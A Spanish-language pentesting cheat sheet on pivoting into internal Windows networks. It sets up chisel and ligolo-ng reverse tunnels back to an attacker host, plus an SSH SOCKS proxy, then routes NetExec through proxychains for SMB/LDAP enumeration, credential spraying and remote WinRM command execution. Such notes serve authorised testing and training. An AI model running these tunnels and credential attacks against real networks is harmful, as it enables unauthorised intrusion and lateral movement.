---
tags:
  - windows
  - active-directory
  - netexec
  - pivoting
  - proxychains
  - tunneling
  - lateral-movement
---
## Uso

Cuando se ha comprometido un host que tiene acceso a una red interna no alcanzable directamente, se puede hacer pivoting usando proxychains para enrutar el tráfico de NetExec a través del host comprometido. Esto permite usar NetExec contra redes internas de forma transparente. Se combina habitualmente con herramientas de tunelado como `chisel`, `ligolo-ng` o `ssh -D`.

Casos de uso principales:
- Usar NetExec contra redes internas desde el atacante
- Enumerar subredes a las que solo se llega desde un host pivote
- Realizar ataques de password spraying, dump de hashes, etc., en redes segmentadas

---

## Cheat Sheet

```bash
# --- Configuración del túnel SOCKS5 con Chisel ---

# En el atacante (servidor chisel)
chisel server -p 8080 --reverse

# En el pivote (cliente chisel, hacia atacante)
chisel client <ATTACKER_IP>:8080 R:socks

# --- Configuración con Ligolo-ng ---

# En el atacante
./proxy -selfcert -laddr 0.0.0.0:11601

# En el pivote
./agent -connect <ATTACKER_IP>:11601 -ignore-cert

# En Ligolo añadir ruta:
# session -> start -> ifconfig -> añadir ruta en Kali
sudo ip route add <red_interna>/24 dev ligolo

# --- Configuración con SSH ---
ssh -D 1080 user@<PIVOTE_IP>     # Túnel SOCKS5 por SSH

# --- Configurar /etc/proxychains4.conf ---
# Al final del archivo:
# socks5  127.0.0.1 1080

# --- Usar NetExec a través del proxy ---
proxychains nxc smb <IP_RED_INTERNA>
proxychains nxc smb <RED_INTERNA>/24 -u <u> -p <p>
proxychains nxc smb <IP> -u <u> -p <p> --shares
proxychains nxc ldap <IP> -u <u> -p <p> --users
proxychains nxc winrm <IP> -u <u> -p <p> -x 'whoami'

# Desactivar resolución DNS por proxychains (usar IPs directas)
# En proxychains.conf: proxy_dns -> comentar o usar IPs

# Escaneo de red interna a través del proxy
proxychains nxc smb <RED>/24 2>/dev/null

# Suprimir output verbose de proxychains
proxychains -q nxc smb <IP> -u <u> -p <p>
```

Configuración típica `/etc/proxychains4.conf`:
```ini
[ProxyList]
socks5  127.0.0.1 1080   # Chisel/SSH
# o
socks5  127.0.0.1 1080   # Ligolo
```

Comparativa de herramientas de pivoting:
| Herramienta | Ventaja | Caso de uso |
|---|---|---|
| `chisel` | Simple, binario único | Pivoting rápido via HTTP |
| `ligolo-ng` | Transparente, sin proxychains | Redes complejas, más cómodo |
| `ssh -D` | Sin herramientas extra | Si hay acceso SSH al pivote |

---

## Troubleshooting

**NetExec se conecta pero muy lento**
- Normal a través de proxy; reducir el número de threads: `--threads 5`
- Evitar escaneos de rangos grandes a través de proxy

**`proxychains` falla con timeout**
- Verificar que el túnel está activo en el pivote
- Comprobar que el puerto SOCKS está escuchando: `ss -tlnp | grep 1080`
- Aumentar timeout en proxychains.conf: `tcp_read_time_out 15000`

**Resolución DNS falla**
- Usar IPs directamente, no nombres de host
- O añadir entradas al `/etc/hosts` local

**NetExec no puede acceder a la red interna aunque chisel esté activo**
- Verificar ruta de red: `ip route`
- En ligolo-ng, asegurarse de haber añadido la ruta: `sudo ip route add <red>/24 dev ligolo`
- Probar con `curl` o `ping` a través del proxy antes de usar NetExec

**Error `[proxychains] Strict chain... <IP>:445 <-- socket error or timeout!`**
- El host destino no tiene el puerto abierto o no es alcanzable desde el pivote
- Verificar conectividad desde el pivote manualmente

**Módulos de NetExec fallan a través de proxy**
- Algunos módulos abren conexiones adicionales que pueden no pasar por el proxy
- Probar con `-M` solo en módulos simples cuando se usa pivoting
